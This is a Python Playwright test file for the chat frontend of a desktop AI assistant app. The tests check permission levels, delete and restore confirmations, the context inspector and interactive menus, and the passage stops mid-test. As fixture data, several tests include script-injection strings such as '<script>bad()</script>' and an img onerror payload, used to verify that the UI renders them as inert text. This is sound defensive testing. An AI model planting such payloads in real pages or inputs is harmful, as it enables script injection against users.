"""Run the shipped frontend in Chromium against an isolated mock desktop bridge."""
from functools import partial
from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
import base64
import threading
import unittest
from playwright.sync_api import sync_playwright

ROOT = Path(__file__).resolve().parents[1]

BRIDGE = r'''
window.__calls = [];
window.__timeouts = {task:{seconds:3600,source:'default',variable:'VERNA_TASK_TIMEOUT',default:3600},
  chat:{seconds:3600,source:'env',variable:'VERNA_CHAT_TIMEOUT',default:3600},
  autonomous:{seconds:12000,source:'default',variable:'VERNA_AUTONOMOUS_TIMEOUT',default:12000},
  tool_creation:{seconds:1800,source:'saved',variable:'VERNA_TOOL_CREATION_TIMEOUT',default:1800}};
window.__attachmentMeta = {};
window.__contextActivity = {task:null,plan:null,changes:[],browsers:[],next_before:null};
window.__tasks = [];
window.__lastTurn = {status:null,ran:false,running:false};
window.__runtime = {model:'Qwen',model_path:'C:/models/qwen.gguf',model_layers:65,cpu_threads:16,context:32768,max_context:262144,draft_tokens:2,mtp_layers:1,loaded:false,
  runtime:{gpu_layers:'auto',threads:0,batch_size:1024,ubatch_size:1024,flash_attention:'auto',cache_type_k:'f16',cache_type_v:'f16',draft_mode:'auto'},
  generation:{num_predict:4096,thinking_budget:-1,temperature:.7,top_k:40,top_p:.9,min_p:0,repeat_penalty:1.12,repeat_last_n:128},
  draft_model:'',projector:'',executable:'C:/runtime/llama-server.exe',backend:'C:/runtime/ggml-vulkan.dll',port:18547,
  embedding_model:'C:/models/encoder.gguf',embedding_context:2048,embedding_port:18548};
window.__messages = Array.from({length:250},(_,i)=>({id:i+1,role:i%2?'assistant':'user',content:`Historical message ${i}`}));
const chats = [{id:1,titulo:'Quality fixture',preview:'Example',atualizado_em:1,project_id:null}];
const state = {conversation_id:1,projects:[],project_id:null,tasks:[],routines:[],artifacts:[],summary:null};
window.__backend = {backend:'llamacpp', strata:{preset:null, url:null, installed:true, state:{state:'stopped', loaded:false, url:null, model:null, started_by_verna:false, error:null}}};
window.__presets = [{name:'Office', model:'qwen', context:131072, tuned:true}, {name:'Fast', model:'qwen', context:32768, tuned:false}];
window.__updates = {ok:true, llamacpp:{installed:{build:12623, commit:'e6d624b9a'}, latest:{build:12648, tag:'b12648', asset:'llama-b12648-bin-win-rocm-10.0-x64.zip', size:284457163}, builds:[12623, 12556]},
  strata:{engine:{installed:'0.1.66', offered:'0.1.66', status:'current'}, control:{installed:'0.1.66', offered:'0.1.66', status:'current'}}};
window.__updateJob = {kind:null, state:'idle', lines:[], result:null, error:null};
window.pywebview = {api:{
  obter_nivel_permissao:async()=>({level:'ask',levels:[{value:'ask',label:'Perguntar'},{value:'read_only',label:'Somente leitura'},{value:'yolo',label:'YOLO'}]}),
  obter_backend:async()=>structuredClone(__backend),
  listar_presets_strata:async()=>({ok:true, presets:structuredClone(__presets)}),
  definir_backend:async(backend, preset)=>{__calls.push({action:'backend', backend, preset});__backend.backend=backend;if(preset!==undefined&&preset!==null)__backend.strata.preset=preset;return {ok:true, backend, preset:__backend.strata.preset};},
  verificar_atualizacoes:async()=>{__calls.push({action:'updates_check'});return structuredClone(__updates);},
  iniciar_atualizacao:async kind=>{__calls.push({action:'update_start', kind});__updateJob={kind, state:'running', lines:['Baixando o llama.cpp b12648… 10%'], result:null, error:null};return {ok:true, kind};},
  status_atualizacao:async()=>structuredClone(__updateJob),
  listar_skills:async()=>({skills:[{name:'research',description:'Pesquisar e verificar fontes'},{name:'review-code',description:'Revisar código com foco em falhas'}],errors:[]}),
  obter_configuracao_modelo:async()=>structuredClone(__runtime),
  salvar_configuracao_modelo:async changes=>{__calls.push({action:'runtime_save',changes});__runtime={...__runtime,...changes};return {ok:true};},
  obter_prazos:async()=>structuredClone(__timeouts),
  salvar_prazos:async values=>{__calls.push({action:'timeouts_save',values});for(const [k,v] of Object.entries(values))__timeouts[k]={...__timeouts[k],seconds:v,source:'saved'};return {ok:true,timeouts:structuredClone(__timeouts)};},
  escolher_arquivo_modelo:async kind=>{__calls.push({action:'runtime_file',kind});return 'C:/models/helper.gguf';},
  listar_ferramentas:async()=>[{name:'spotify',description:'Buscar e controlar músicas'},{name:'file_ops',description:'Ler e editar arquivos'},{name:'web_search',description:'Pesquisar na web'}],
  escolher_arquivos:async()=>{__calls.push({action:'attach_picker'});return [];},
  iniciar: async()=>({conversas:chats,ativa_id:1,mensagens:__messages.slice(130),history_page:{offset:130,total:250}}),
  listar_conversas: async()=>chats,
  nova_conversa: async()=>{__messages=[];return {conversas:chats,ativa_id:1,mensagens:[],history_page:{offset:0,total:0}};},
  obter_opcoes_nivel_thinking:async()=>[{value:'ligado',label:'Ligado'}],
  obter_nivel_thinking:async()=>'ligado', definir_nivel_thinking:async(value)=>{__calls.push({action:'thinking',value});return true;},
  descarregar_modelo:async()=>{__calls.push({action:'model_unload'});return {ok:true,unloaded:true};},
  listar_modelos:async()=>({directory:'C:/models',errors:[],models:[{path:'C:/models/qwen.gguf',name:'Qwen',architecture:'qwen35',layers:65,context:32768,thinking_values:[false,true],selected:true}]}),
  selecionar_modelo:async(path)=>{__calls.push({action:'model_select',path});return {ok:true,model:'Qwen'};},
  previsualizar_configuracao_modelo:async changes=>{__calls.push({action:'runtime_preview',changes});return {ok:true,...structuredClone(__runtime),...(window.__preview||{})};},
  abrir_pasta_modelos:async()=>true,
  status_inferencia:async()=>({model:'fixture',backend:'llamacpp',engine:'configured',requests:[{model:'fixture',status:'ok',duration_ms:1500,prompt_eval_count:100,eval_count:20,eval_duration:1e9,first_token_ms:250}]}),
  workspace:async(action,args)=>{
    __calls.push({action,args});
    let data={};
    if(action==='attachments_describe')data=args.paths.map(path=>__attachmentMeta[path]);
    if(action==='attachment'){
      data={path:'C:/fixture/'+args.name,name:args.name,kind:'image',supported:true,extension:'.png',thumbnail:'data:image/png;base64,'+args.base64};
      __attachmentMeta[data.path]=data;
    }
    if(action==='state')data={...state,tasks:__tasks};
    if(action==='context_activity')data=structuredClone(__contextActivity);
    if(action==='last_turn')data={conversation_id:args.conversation_id??1,...__lastTurn};
    if(action==='task_restore_files'){
      data={task_id:args.id,files:args.files.map(path=>({path,status:'restored'}))};
      const task=__contextActivity.undo_tasks.find(item=>item.id===args.id);
      task.files=task.files.filter(path=>!args.files.includes(path));
      task.restored+=args.files.length;
    }
    if(action==='conversation_messages'){
      const offset=args.offset??Math.max(0,__messages.length-120),limit=args.limit??120;
      data={conversation_id:args.conversation_id??1,messages:__messages.slice(offset,offset+limit),offset,total:__messages.length};
    }
    if(action==='conversation_search'){
      const offset=args.offset||0;
      const items=Array.from({length:offset?2:20},(_,i)=>({conversation_id:1,message_id:offset+i+1,message_index:i,titulo:'Search fixture',content:`Match ${offset+i}`}));
      data={items,next_offset:offset?null:20,has_more:!offset};
    }
    if(action==='conversation_relations')data={origin:null,children:[]};
    if(action==='message_locate')data={conversation_id:1,message_id:args.message_id,message_index:args.message_id-1};
    if(action==='session_save')data={saved:true,draft_blocked:false};
    if(action==='inbox_list')data={items:[],unread:0,config:{days:30,limit:100}};
    if(action==='voice_stop')data={text:'Recorded voice'};
    return {ok:true,data};
  },
  enviar_mensagem: async(text,paths=[])=>{
    __messages.push({id:__messages.length+1,role:'user',content:text,attachments:paths.map(path=>({path,name:__attachmentMeta[path]?.name||path}))});
    return new Promise((resolve,reject)=>{
      window.__finish=text=>{__messages.push({id:__messages.length+1,role:'assistant',content:text});resolve(text);};
      window.__fail=()=>reject(new Error('fixture failure'));
    });
  },
  cancelar_modo_autonomo:async()=>{window.__finish?.('Tarefa cancelada.');return true;},
  responder_confirmacao:async(id,accepted)=>{__calls.push({action:'confirmation',id,accepted});return true;},
  responder_menu:async(id,value)=>{__calls.push({action:'menu',id,value});return true;},
  listar_acoes:async()=>[],listar_lembretes:async()=>({items:[],timezone:'America/Cuiaba'})
}};
'''


class QuietHandler(SimpleHTTPRequestHandler):
    def log_message(self, *args):
        pass


class FrontendTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.server = ThreadingHTTPServer(('127.0.0.1', 0), partial(QuietHandler, directory=str(ROOT / 'App/ui')))
        cls.server_thread = threading.Thread(target=cls.server.serve_forever, daemon=True)
        cls.server_thread.start()
        cls.playwright = sync_playwright().start()
        try:
            cls.browser = cls.playwright.chromium.launch(headless=True)
        except Exception:
            cls.server.shutdown()
            cls.server.server_close()
            cls.playwright.stop()
            raise

    @classmethod
    def tearDownClass(cls):
        cls.browser.close()
        cls.playwright.stop()
        cls.server.shutdown()
        cls.server.server_close()
        cls.server_thread.join(timeout=2)

    def setUp(self):
        self.context = self.browser.new_context(viewport={'width':1440,'height':1000})
        self.addCleanup(self.context.close)
        self.page = self.context.new_page()
        self.errors = []
        self.page.on('pageerror', lambda error: self.errors.append(str(error)))
        self.page.add_init_script(BRIDGE)
        self.page.goto(f'http://127.0.0.1:{self.server.server_port}/index.html')
        self.page.evaluate("window.dispatchEvent(new Event('pywebviewready'))")
        self.page.wait_for_function('conversaAtivaId === 1 && window.vernaWorkspace && historyOffset === 130')

    def start_generation(self):
        self.page.locator('#input').fill('Test request')
        self.page.locator('#sendBtn').click()
        self.page.wait_for_function('!!window.__finish')
        self.page.evaluate("vernaUI.onTexto({kind:'reset',request_id:'current',conversation_id:1,ui_request_id:activeTextGeneration})")

    def test_verification_detail_appears_as_text_in_plan_and_tasks(self):
        detail = '<out.txt>: o arquivo deve terminar com uma quebra de linha.'
        self.page.evaluate('''detail => {
          const task = {id:'deliverable',conversation_id:1,objective:'Atualizar arquivo',status:'incomplete',
            response_delivered:true,verification:'unverified',verification_detail:detail};
          window.__tasks = [task];
          __contextActivity.task = task;
          vernaContext.open('plan');
        }''', detail)
        plan = self.page.locator('#contextPlan')
        plan.get_by_text('Resposta entregue · Ação não verificada', exact=True).wait_for()
        plan.get_by_text(detail, exact=True).wait_for()
        self.page.evaluate("vernaWorkspace.open('tasks')")
        tasks = self.page.locator('#workspacePanel')
        tasks.get_by_text('Incompleta · Atualizar arquivo', exact=True).click()
        tasks.get_by_text('Resposta entregue · Ação não verificada', exact=True).wait_for()
        tasks.get_by_text(detail, exact=True).wait_for()
        self.assertEqual(self.errors, [])

    def test_auto_permission_is_explicit_and_expires_after_one_run(self):
        from tools import permissions
        from unittest.mock import patch
        self.page.locator('#toolsMenuBtn').click()
        self.page.locator('#autonomoSwitchWrap').click()
        self.assertTrue(self.page.locator('#autonomoSwitch').is_checked())
        from App.verna_ui_bridge import Api
        from unittest.mock import Mock
        bridge = Mock(conversation_id_ativa=1, _state_lock=threading.RLock())
        with patch.object(permissions, 'get_level', return_value='ask'):
            Api.enviar_mensagem_autonoma(bridge, 'Teste')
        level = bridge._run_desktop_task.call_args.kwargs['permission_level']
        self.assertEqual(level, 'ask')
        bar = self.page.locator('#permissionSelect')
        self.assertEqual(bar.input_value(), level)
        self.assertTrue(bar.is_enabled())
        bar.select_option('yolo')
        self.assertEqual(self.page.evaluate('window.takeAutoPermission()'), 'yolo')
        self.assertEqual(bar.input_value(), 'ask')
        self.assertEqual(self.page.locator('#permissionLevelSetting').input_value(), 'ask')
        if not self.page.locator('#toolsMenu').is_visible():
            self.page.locator('#toolsMenuBtn').click()
        self.page.locator('#autonomoSwitchWrap').click()
        self.assertEqual(bar.input_value(), 'ask')
        self.assertTrue(bar.is_enabled())
        self.page.evaluate("() => { window.pywebview.api.definir_nivel_permissao = async level => ({level}); }")
        bar.select_option('read_only')
        if not self.page.locator('#toolsMenu').is_visible():
            self.page.locator('#toolsMenuBtn').click()
        self.page.locator('#autonomoSwitchWrap').click()
        self.assertTrue(self.page.locator('#autonomoSwitch').is_checked())
        self.assertEqual(bar.input_value(), 'read_only')
        self.assertEqual(self.errors, [])

    def test_delete_chat_names_lost_backups_and_requires_confirmation(self):
        self.page.evaluate("""() => { window.pywebview.api.excluir_conversa = async id => {
            __calls.push({action:'delete', id});
            return window.pywebview.api.iniciar();
        }; }""")
        dialog = self.page.locator('#deleteChatDialog')
        for confirm in (False, True):
            self.page.evaluate("window.deleting = excluirConversa(1); void 0")
            dialog.wait_for()
            self.assertIn('desfazer', dialog.inner_text())
            self.assertFalse(self.page.evaluate("__calls.some(c => c.action === 'delete')"))
            if confirm:
                dialog.get_by_text('Excluir conversa', exact=True).click()
            else:
                self.page.keyboard.press('Escape')
            dialog.wait_for(state='hidden')
            self.page.evaluate('window.deleting')
        self.page.wait_for_function("__calls.some(c => c.action === 'delete' && c.id === 1)")
        self.assertEqual(self.errors, [])

    def test_delete_decisions_have_one_owner(self):
        self.page.evaluate("""async () => {
            const box = document.getElementById('deleteChatDialog');
            window.pywebview.api.excluir_conversa = async id => {
                __calls.push({action:'delete', id});
                return window.pywebview.api.iniciar();
            };
            const first = excluirConversa(1);
            box.close('cancel');
            const second = excluirConversa(2);
            if (box.open) box.querySelector('[value="delete"]').click();
            await Promise.all([first, second]);
        }""")
        self.assertEqual(self.page.evaluate("__calls.filter(c => c.action === 'delete')"), [])

    def test_file_restore_requires_selection_and_explicit_confirmation(self):
        self.page.evaluate(r'''__contextActivity.undo_tasks = [
          {id:'active',started:3,objective:'Tarefa em andamento',active:true,files:['C:/project/active.txt'],restored:0,unavailable:[]},
          {id:'finished',started:2,objective:'Tarefa finalizada',active:false,files:['C:/project/a.txt','C:/project/b.txt'],restored:0,unavailable:[]}
        ];
        vernaContext.open('changes');''')
        picker = self.page.get_by_role('combobox', name='Tarefa para desfazer')
        self.page.get_by_text('A restauração fica disponível quando a tarefa termina.').wait_for()
        picker.select_option('finished')
        review = self.page.get_by_role('button', name='Revisar restauração')
        self.assertTrue(review.is_disabled())
        self.page.get_by_role('checkbox', name='C:/project/a.txt').check()
        review.click()
        confirm = self.page.get_by_role('button', name='Confirmar restauração')
        confirm.wait_for()
        self.assertFalse(self.page.evaluate('__calls.some(c=>c.action==="task_restore_files")'))
        confirm.click()
        self.page.get_by_text('Desfeito · C:/project/a.txt', exact=True).wait_for()
        call = self.page.evaluate('__calls.find(c=>c.action==="task_restore_files")')
        self.assertEqual(call['args'], {'conversation_id': 1, 'id': 'finished', 'files': ['C:/project/a.txt']})
        self.assertEqual(self.page.get_by_role('checkbox', name='C:/project/a.txt').count(), 0)
        self.assertTrue(self.page.get_by_role('checkbox', name='C:/project/b.txt').is_visible())
        self.assertEqual(self.errors, [])

    def test_context_inspector_shows_plan_diff_and_browser_one_at_a_time(self):
        self.page.evaluate(r'''__contextActivity = {
          task:{id:'t',objective:'Preparar o corpus',status:'running',pending:['Validar os dados']},
          plan:{id:2,started:2,steps:[{step:'Baixar dados',status:'completed'},{step:'Treinar <script>bad()</script>',status:'in_progress'}]},
          changes:[{id:4,path:'C:/project/train.py',tool:'file_ops',action:'edit',status:'returned',started:2,
            diff:'@@ -1 +1 @@\n-old\n+<script>bad()</script>',result:'{"changed":true}'}],
          browsers:[{id:5,session:'s',started:3,url:'https://example.com',title:'Example corpus',tabs:[{tab:0,tab_id:'t1',url:'https://example.com',active:true}]}],next_before:null};
          vernaContext.open('plan');''')
        self.page.wait_for_function('document.querySelectorAll(".inspector-steps li").length === 2')
        self.assertEqual(self.page.locator('#contextPlan progress').get_attribute('value'), '1')
        self.assertEqual(self.page.locator('#contextPlan script').count(), 0)
        self.assertIn('Preparar o corpus', self.page.locator('#contextPlan').inner_text())
        self.page.get_by_role('tab', name='Alterações', exact=True).click()
        self.page.wait_for_selector('.inspector-diff')
        self.assertTrue(self.page.locator('#contextPlan').is_hidden())
        self.assertIn('<script>bad()</script>', self.page.locator('.diff-add').inner_text())
        self.assertEqual(self.page.locator('.inspector-diff script').count(), 0)
        self.assertEqual(self.page.locator('.diff-add-count').inner_text(), '+1')
        self.page.keyboard.press('ArrowRight')
        self.assertEqual(self.page.evaluate('vernaContext.active'), 'browser')
        self.page.wait_for_selector('.inspector-browser-card')
        self.assertIn('Example corpus', self.page.locator('#contextBrowser').inner_text())
        self.assertTrue(self.page.locator('#contextChanges').is_hidden())
        self.assertFalse(self.page.evaluate('__calls.some(c=>c.action==="browser")'))
        self.assertEqual(self.errors, [])

    def test_context_inspector_discards_late_response_on_conversation_change(self):
        self.page.evaluate('''const originalWorkspace=pywebview.api.workspace;
          pywebview.api.workspace=(action,args)=>action==='context_activity'
            ? new Promise(resolve=>window.__resolveInspector=resolve) : originalWorkspace(action,args);
          vernaContext.open('changes');''')
        self.page.wait_for_function('!!window.__resolveInspector')
        self.page.evaluate('''conversaAtivaId=2;
          window.dispatchEvent(new CustomEvent('verna:conversation',{detail:{id:2}}));
          __resolveInspector({ok:true,data:{changes:[{id:1,path:'C:/old-secret.txt'}]}});''')
        self.assertNotIn('old-secret.txt', self.page.locator('#contextChanges').text_content())
        self.page.evaluate('vernaContext.open("changes")')
        self.assertNotIn('old-secret.txt', self.page.locator('#contextChanges').text_content())
        self.assertEqual(self.errors, [])

    def test_context_inspector_fits_narrow_panel_and_restores_layout_tab(self):
        self.page.set_viewport_size({'width':390,'height':740})
        self.page.evaluate('vernaContext.resize(320);vernaContext.open("changes")')
        self.page.wait_for_selector('#contextChanges .inspector-empty')
        self.assertFalse(self.page.locator('#resultPreview').evaluate('e=>e.scrollWidth > e.clientWidth'))
        self.assertEqual(self.page.get_by_role('tab', selected=True).inner_text(), 'Alterações')
        self.page.evaluate('vernaLayouts.apply("focus");vernaLayouts.restore()')
        self.assertEqual(self.page.evaluate('vernaContext.active'), 'changes')
        self.page.reload()
        self.page.evaluate("window.dispatchEvent(new Event('pywebviewready'))")
        self.page.wait_for_function("vernaContext.active === 'changes' && !document.getElementById('resultPreview').hidden")
        self.page.get_by_role('tab', name='Arquivo', exact=True).focus()
        self.page.keyboard.press('End')
        self.assertEqual(self.page.evaluate('vernaContext.active'), 'inference')
        self.page.keyboard.press('Escape')
        self.assertTrue(self.page.locator('#resultPreview').is_hidden())
        self.assertEqual(self.errors, [])

    def test_hover_keeps_inspector_rows_and_disclosures_inside_scroll_bounds(self):
        for width in (1440, 390):
            with self.subTest(width=width):
                self.page.set_viewport_size({'width':width,'height':900})
                self.page.evaluate('''__contextActivity = {task:null,plan:null,browsers:[],next_before:null,
                  changes:[{id:101,path:'C:/skills/SKILL.md',tool:'file_ops',action:'write',status:'returned',started:1,result:'Arquivo atualizado'}]};
                  vernaContext.open('changes');''')
                self.page.wait_for_selector('.inspector-file')
                # Measure after the panel's entrance animation, not during its slide-in.
                self.page.wait_for_function("document.getAnimations().every(a => a.playState !== 'running' || a.effect.getTiming().iterations === Infinity)")
                for selector in ('.inspector-file', '.inspector-raw summary'):
                    control = self.page.locator(selector)
                    self.page.mouse.move(0, 0)
                    self.page.wait_for_timeout(180)
                    before = control.bounding_box()
                    control.hover()
                    self.page.wait_for_timeout(180)
                    after = control.bounding_box()
                    self.assertAlmostEqual(before['width'], after['width'], delta=.5)
                    self.assertAlmostEqual(before['x'], after['x'], delta=.5)
                    self.assertAlmostEqual(before['y'], after['y'], delta=.5)
                    self.assertTrue(self.page.locator('.inspector-file-list').evaluate('e=>e.scrollWidth<=e.clientWidth'))
                    self.assertTrue(self.page.locator('#resultPreview').evaluate('e=>e.scrollWidth<=e.clientWidth'))
                was_open = self.page.locator('.inspector-raw').get_attribute('open') is not None
                self.page.locator('.inspector-raw summary').click()
                self.assertEqual(self.page.locator('.inspector-raw').get_attribute('open') is not None, not was_open)
                self.assertEqual(self.page.locator('.inspector-raw summary').evaluate('e=>getComputedStyle(e).display'), 'list-item')
                self.page.evaluate("vernaContext.close()")
        self.assertEqual(self.errors, [])

    def test_context_inspector_refresh_preserves_details_and_paginates_with_visible_errors(self):
        self.page.evaluate(r'''__contextActivity = {task:null,plan:null,browsers:[],next_before:100,
          changes:[{id:101,path:'C:/new.py',tool:'file_ops',action:'edit',status:'returned',started:1,diff:'@@ -1 +1 @@\n-old\n+new',result:'Edited'}]};
          const original=pywebview.api.workspace;
          pywebview.api.workspace=(action,args)=>{
            if(action==='context_activity' && args.before===100) {
              __calls.push({action,args});
              return Promise.resolve({ok:true,data:{task:null,plan:null,browsers:[],next_before:null,
                changes:[{id:99,path:'C:/older.py',tool:'write_file',action:'write',status:'error',started:0,result:'Error: denied'}]}});
            }
            return original(action,args);
          };
          vernaContext.open('changes');''')
        self.page.wait_for_selector('.inspector-diff')
        self.page.locator('.inspector-raw summary').click()
        self.page.evaluate('window.__originalDiff=document.querySelector(".inspector-diff")')
        self.page.locator('.inspector-refresh').click()
        self.page.wait_for_function('!document.querySelector(".inspector-refresh").disabled')
        self.assertTrue(self.page.evaluate('__originalDiff === document.querySelector(".inspector-diff")'))
        self.assertTrue(self.page.locator('.inspector-raw').get_attribute('open') is not None)
        self.page.get_by_role('button', name='Carregar registros anteriores').click()
        self.page.wait_for_function('document.querySelectorAll(".inspector-file").length===2')
        self.page.locator('.inspector-file').nth(1).click()
        self.assertIn('Falhou', self.page.locator('.inspector-file').nth(1).inner_text())
        self.assertIn('não forneceu um diff', self.page.locator('#contextChanges').inner_text())
        self.page.evaluate('''pywebview.api.workspace=async()=>{throw new Error('Sem conexão')};
          vernaContext.open('changes');''')
        self.page.wait_for_selector('#contextChanges [role=alert]')
        self.assertIn('Sem conexão', self.page.locator('#contextChanges [role=alert]').inner_text())
        self.assertEqual(self.page.locator('.inspector-file').count(), 2)
        self.assertEqual(self.errors, [])

    def test_interactive_menu_choices_use_native_modal_keyboard_and_restore_focus(self):
        self.page.locator('#input').focus()
        self.page.evaluate("vernaUI.onMenuNeeded({id:'choice',question:'Qual caminho?',options:['Site pessoal','Loja virtual'],allow_custom:true})")
        dialog = self.page.get_by_role('dialog', name='Qual caminho?')
        self.assertTrue(dialog.evaluate("e=>e.matches(':modal')"))
        choices = dialog.locator('.menu-option')
        self.assertTrue(choices.first.evaluate('e=>e===document.activeElement'))
        dialog.get_by_role('button', name='Cancelar', exact=True).focus()
        for _ in range(8):
            self.page.keyboard.press('Tab')
            self.assertTrue(dialog.evaluate('e=>e.contains(document.activeElement)'))
        choices.first.focus()
        self.page.keyboard.press('ArrowUp')
        self.assertTrue(choices.nth(1).evaluate('e=>e===document.activeElement'))
        self.assertEqual(self.page.evaluate('__calls.filter(c=>c.action==="menu").length'), 0)
        self.page.keyboard.press('Enter')
        dialog.wait_for(state='detached')
        self.assertEqual(self.page.evaluate('__calls.find(c=>c.action==="menu")'),
                         {'action':'menu','id':'choice','value':'Loja virtual'})
        self.assertEqual(self.page.evaluate('document.activeElement.id'), 'input')
        self.assertEqual(self.errors, [])

    def test_interactive_menu_open_question_custom_enter_and_escape_cancel(self):
        self.page.evaluate("vernaUI.onMenuNeeded({id:'open',question:'Qual horário?'})")
        custom = self.page.get_by_role('textbox', name='Sua resposta')
        self.assertTrue(custom.evaluate('e=>e===document.activeElement'))
        self.assertTrue(self.page.get_by_role('button', name='Enviar resposta', exact=True).is_disabled())
        custom.fill('Amanhã')
        custom.press('End')
        custom.press('Shift+Enter')
        custom.type('às 9h')
        custom.press('Enter')
        self.page.locator('.toolkit-menu').wait_for(state='detached')
        self.assertEqual(self.page.evaluate('__calls.find(c=>c.action==="menu").value'), 'Amanhã\nàs 9h')
        self.page.evaluate("vernaUI.onMenuNeeded({id:'cancel',question:'Escolha',options:['A','B'],allow_custom:false})")
        self.assertEqual(self.page.locator('.toolkit-menu textarea').count(), 0)
        self.page.keyboard.press('Escape')
        self.page.locator('.toolkit-menu').wait_for(state='detached')
        self.assertIsNone(self.page.evaluate('__calls.find(c=>c.id==="cancel").value'))
        self.assertEqual(self.errors, [])

    def test_interactive_menu_preserves_failed_answer_and_blocks_duplicate_submission(self):
        self.page.evaluate("() => { pywebview.api.responder_menu=async(id,value)=>{__calls.push({action:'menu',id,value});throw Error('offline');}; }")
        self.page.evaluate("vernaUI.onMenuNeeded({id:'retry',question:'Qual nome?'})")
        custom = self.page.locator('#toolkitMenuCustom')
        custom.fill('Meu projeto')
        custom.press('Enter')
        self.page.wait_for_function("document.querySelector('.menu-status').textContent.includes('Sua resposta foi mantida')")
        self.assertEqual(custom.input_value(), 'Meu projeto')
        self.assertFalse(custom.is_disabled())
        self.page.evaluate("() => { pywebview.api.responder_menu=(id,value)=>{__calls.push({action:'menu',id,value});return new Promise(r=>window.__resolveMenu=r);}; }")
        custom.press('Enter')
        self.page.wait_for_function('!!window.__resolveMenu')
        self.assertTrue(custom.is_disabled())
        self.page.keyboard.press('Enter')
        self.assertEqual(self.page.evaluate('__calls.filter(c=>c.id==="retry").length'), 2)
        self.page.evaluate('__resolveMenu(true)')
        self.page.locator('.toolkit-menu').wait_for(state='detached')
        self.assertEqual(self.errors, [])

    def test_interactive_menu_late_response_cannot_close_new_question(self):
        self.page.evaluate("() => { pywebview.api.responder_menu=()=>new Promise(r=>window.__resolveOldMenu=r); }")
        self.page.evaluate("vernaUI.onMenuNeeded({id:'old',question:'Antiga',options:['A']})")
        self.page.locator('.menu-option').click()
        self.page.evaluate("vernaUI.onMenuNeeded({id:'new',question:'Nova',options:['B']})")
        self.page.evaluate('__resolveOldMenu(true)')
        self.assertTrue(self.page.get_by_role('dialog', name='Nova', exact=True).is_visible())
        self.assertFalse(self.page.locator('.menu-option').is_disabled())
        self.page.evaluate("vernaUI.onMenuExpired('old')")
        self.assertTrue(self.page.get_by_role('dialog', name='Nova', exact=True).is_visible())
        self.page.evaluate("vernaUI.onMenuExpired('new')")
        self.assertEqual(self.page.locator('.toolkit-menu').count(), 0)
        self.assertEqual(self.errors, [])

    def test_interactive_menu_rejected_response_can_be_dismissed(self):
        self.page.evaluate("() => { pywebview.api.responder_menu=async()=>false; }")
        self.page.evaluate("vernaUI.onMenuNeeded({id:'expired',question:'Expirada',options:['A']})")
        self.page.locator('.menu-option').click()
        self.page.wait_for_function("document.querySelector('.menu-status').textContent.includes('não está mais disponível')")
        self.page.get_by_role('button', name='Fechar pergunta').click()
        self.assertEqual(self.page.locator('.toolkit-menu').count(), 0)
        self.assertEqual(self.errors, [])

    def test_interactive_menu_is_theme_aware_safe_and_fits_small_screens(self):
        out = ROOT / 'output/interactive-menu'
        out.mkdir(parents=True, exist_ok=True)
        for theme, width in [('dark',1440),('light',1440),('ocean',390),('sepia',390)]:
            with self.subTest(theme=theme, width=width):
                self.page.set_viewport_size({'width':width,'height':844})
                self.page.evaluate('(theme)=>vernaAppearance.set({theme,scale:"120"})', theme)
                self.page.evaluate("vernaUI.onMenuNeeded({id:'layout',question:'Como você quer continuar?',options:['Criar um site pessoal','Montar uma loja virtual','<img src=x onerror=alert(1)>'],allow_custom:true})")
                dialog = self.page.locator('.toolkit-menu')
                self.assertEqual(dialog.locator('img').count(), 0)
                self.assertEqual(dialog.evaluate('(e)=>getComputedStyle(e).color'),
                                 self.page.locator('body').evaluate('(e)=>getComputedStyle(e).color'))
                box = dialog.bounding_box()
                self.assertGreaterEqual(box['x'], 0)
                self.assertGreaterEqual(box['y'], 0)
                self.assertLessEqual(box['x']+box['width'], width)
                self.assertLessEqual(box['y']+box['height'], 845)
                self.assertTrue(dialog.evaluate('(e)=>e.scrollWidth<=e.clientWidth'))
                self.page.keyboard.press('Tab')
                self.assertTrue(dialog.evaluate('(e)=>e.contains(document.activeElement)'))
                self.page.screenshot(path=str(out/f'popup-{theme}-{width}.png'), animations='disabled')
                self.page.evaluate("vernaUI.onMenuExpired('layout')")
        self.assertEqual(self.errors, [])

    def emit(self, text, request='current', cid=1):
        self.page.evaluate('(p)=>vernaUI.onTexto({...p,ui_request_id:activeTextGeneration})', {'kind':'delta','request_id':request,'conversation_id':cid,'text':text})
        self.page.wait_for_timeout(30)

    def test_boot_loads_only_latest_page_with_global_indices(self):
        self.assertEqual(self.page.locator('#chatScroll [data-message-index]').count(), 120)
        self.assertEqual(self.page.locator('#chatScroll [data-message-index]').first.get_attribute('data-message-index'), '130')
        self.assertEqual(self.errors, [])

    def test_at_menu_filters_inserts_tool_without_sending_and_keeps_draft(self):
        self.page.locator('#input').fill('Use @spo')
        self.page.wait_for_function('document.querySelector("#toolMentions [role=option]")?.textContent.includes("spotify")')
        self.page.locator('#input').press('Enter')
        self.assertEqual(self.page.locator('#input').input_value(),'Use @spotify ')
        self.assertTrue(self.page.locator('#toolMentions').is_hidden())
        self.assertFalse(self.page.evaluate('Boolean(window.__finish)'))
        self.assertEqual(self.errors,[])

    def test_at_menu_attach_and_keyboard_navigation(self):
        self.page.locator('#input').fill('@')
        self.page.wait_for_function('document.querySelectorAll("#toolMentions [role=option]").length===6')
        self.page.locator('#input').press('ArrowDown')
        self.page.locator('#input').press('ArrowDown')
        self.page.locator('#input').press('ArrowDown')
        self.page.locator('#input').press('Tab')
        self.assertEqual(self.page.locator('#input').input_value(),'@spotify ')
        self.page.locator('#input').fill('Look at @anexar')
        self.page.locator('#toolMentions [role=option]').click()
        self.page.wait_for_function('__calls.some(c=>c.action==="attach_picker")')
        self.assertEqual(self.page.locator('#input').input_value(),'Look at ')
        self.assertEqual(self.errors,[])

    def test_at_menu_dismissal_and_email_do_not_trigger(self):
        self.page.locator('#input').fill('user@example.com')
        self.assertTrue(self.page.locator('#toolMentions').is_hidden())
        self.page.locator('#input').fill('@')
        self.page.locator('#input').press('Escape')
        self.assertTrue(self.page.locator('#toolMentions').is_hidden())
        self.assertEqual(self.page.locator('#input').input_value(),'@')
        self.page.locator('#input').fill('@no_such_tool')
        self.page.wait_for_function('document.getElementById("toolMentions").textContent.includes("Nenhuma skill ou ferramenta")')
        self.page.locator('#chatScroll').click()
        self.assertTrue(self.page.locator('#toolMentions').is_hidden())
        self.assertEqual(self.errors,[])

    def test_at_menu_stays_within_composer_on_desktop_and_mobile(self):
        for width in (1440,600):
            self.page.set_viewport_size({'width':width,'height':900})
            self.page.locator('#input').fill('@')
            self.page.wait_for_function('document.querySelectorAll("#toolMentions [role=option]").length===6')
